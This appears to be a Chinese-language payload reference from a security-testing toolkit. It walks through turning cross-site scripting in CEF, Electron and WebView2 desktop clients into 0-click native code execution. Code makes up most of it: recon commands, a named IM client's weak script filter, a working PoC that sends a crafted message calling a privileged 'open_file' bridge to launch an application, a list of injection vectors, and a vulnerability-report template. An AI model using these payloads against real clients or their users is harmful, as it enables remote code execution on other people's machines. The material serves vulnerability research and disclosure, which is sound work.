# payload 原文 · client-xss-to-rce

> 来源：DJ 原包 client-xss-to-rce.md，代码块原样搬入（18 块 / 150 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## Phase 1：架构识别（5 分钟）

```zsh
# 1. 判断框架
plutil -p '<App>.app/Contents/Info.plist' | egrep 'BundleIdentifier|Version'
ls '<App>.app/Contents/Frameworks/' | grep -iE 'electron|cef'

# 2. 定位前端代码
find '<App>.app/Contents/Resources' -name '*.js' -o -name '*.html'

# 3. 定位原生桥库
find '<App>.app/Contents/Frameworks' -name '*.dylib' -o -name '*.dll'
```


## Phase 2：前端静态分析（30 分钟）

```zsh
# 1. 搜索危险 sink
rg -n 'dangerouslySetInnerHTML|innerHTML|\.eval\(|new Function|document\.write' ./resources/

# 2. 搜索过滤函数（在 sink 附近）
rg -n 'function.*replace|\.replace\(/' ./resources/

# 3. 搜索原生桥
rg -n 'FrameApi|ipcRenderer|cefQuery|chrome\.send|messageHandlers' ./resources/

# 4. 搜索协议入口
rg -n 'createMessage|sendMessage|session\.send|postMessage' ./resources/
```


## Phase 3：过滤绕过分析（15 分钟）

```javascript
// 示例：京麦咚咚的过滤函数
function ze(e) {
  return e ? e.replace(/<.*?script.*?>/g, "") : e;
}
```

```html
<img src=x onerror="console.log(1)">
```


## Phase 4：原生桥分析（15 分钟）

```zsh
# strings 定位桥命令
strings -a lib<name>.dylib | rg 'open_file|execute|shell|command|launch'

# 反汇编确认（Hopper/Ghidra）
# 找到处理函数 → 分析 JSON 字段解析 → 分析分支逻辑 → 确认权限校验
```


## Phase 5：协议入口分析（10 分钟）

```javascript
// DevTools Console 探查
window.session                    // 会话对象
window.session.customer           // 当前用户
window.session.createMessage      // 创建消息
window.session.send               // 发送消息

// 分析消息结构
// template2 + nativeId + data[].content → sink
```


## Phase 6：PoC 构造（10 分钟）

```javascript
// 1. XSS payload
const payload =
  '<img src=invalid://poc ' +
  'onerror="window.FrameApi.send(' +
  '{url:&quot;/System/Applications/Calculator.app&quot;,type:1},' +
  '&quot;open_file&quot;)">';

// 2. 协议消息
const msg = window.session.createMessage(
  "template2",
  {
    template: { url: "", code: "", nativeId: "40200003" },
    data: [{ type: 1, content: payload }]
  },
  false,
  sid
);

// 3. 发送
await window.session.send(msg);
```


## dangerouslySetInnerHTML（React）

```javascript
// payload 直接进 __html
<div dangerouslySetInnerHTML={{__html: userInput}} />
```


## innerHTML（原生）

```javascript
element.innerHTML = userInput;
```


## eval / new Function

```javascript
eval(userInput);
new Function(userInput)();
```


## CEF FrameApi

```javascript
window.FrameApi.send({url: '/System/Applications/Calculator.app', type: 1}, 'open_file');
```


## Electron ipcRenderer

```javascript
window.electronAPI.openFile('/System/Applications/Calculator.app');
// 或
window.ipcRenderer.send('open-file', '/System/Applications/Calculator.app');
```


## WebView2

```javascript
window.chrome.webview.postMessage({
  command: 'openFile',
  path: '/System/Applications/Calculator.app'
});
```


## IM 消息

```javascript
window.session.createMessage('template2', {data:[{content: payload}]}, false, sid);
window.session.send(msg);
```


## postMessage

```javascript
window.postMessage({type: 'render', content: payload}, '*');
```


## WebSocket

```javascript
socket.send(JSON.stringify({type: 'message', content: payload}));
```


## deep link

```text
myapp://render?content=<img%20src=x%20onerror=...>
```


## 四、报告模板

```markdown
---
severity: P0/Critical
title: <客户端名称> <功能点> <漏洞类型> 0click RCE
target: <客户端名称>
type: CWE-79 + CWE-94 + 高权限原生桥滥用
date: <日期>
---

## 1. 漏洞摘要

<客户端>内嵌的<功能点>在渲染<消息类型>时，会将<字段名>经过<过滤函数>
后直接传给<sink>。现有过滤逻辑<弱点描述>。攻击者发送<payload>后，
目标在接收/重新渲染消息时自动执行 JavaScript。

<功能点>同时暴露了高权限原生桥<桥名>。页面 JavaScript 可令原生客户端
<原生操作>。传入<目标应用路径>后，可在不点击的情况下启动<应用>，
形成从<入口>到本地原生能力的远程代码执行链。

## 2. 基本信息

| 项目 | 内容 |
|---|---|
| 客户端 | <名称> |
| 测试版本 | <版本> |
| Bundle ID | <ID> |
| 框架 | <CEF/Electron> <版本> |
| 测试平台 | <macOS/Windows> |
| 漏洞类型 | CWE-79、CWE-94 / 高权限原生桥滥用 |
| 攻击入口 | <入口描述> |
| 用户交互 | 0click（当前会话）/ 重新渲染触发（历史消息） |
| 建议严重性 | Critical |
| CVSS 3.1 | 9.x |

## 3. 影响版本与文件

应用目录：<路径>
存在漏洞的前端文件：<路径>
处理原生桥命令的动态库：<路径>

## 4. 漏洞根因

### 4.1 不可信内容进入 <sink>
<代码片段 + 分析>

### 4.2 消息接收与自动渲染路径
<数据流分析>

### 4.3 页面 JavaScript 可直接调用高权限原生桥
<桥分析>

### 4.4 完整利用链
<流程图>

## 5. 已确认动态证据

### 5.1 单聊
<目标信息 + payload + 结果>

### 5.2 群聊
<目标信息 + payload + 结果>

## 6. 复现步骤

### 6.1 受害端准备
### 6.2 发送端准备
### 6.3 执行 PoC
### 6.4 验证结果

## 7. 最小 PoC
<JS 代码>

## 8. 安全影响
## 9. 修复建议
## 10. 测试清理
```
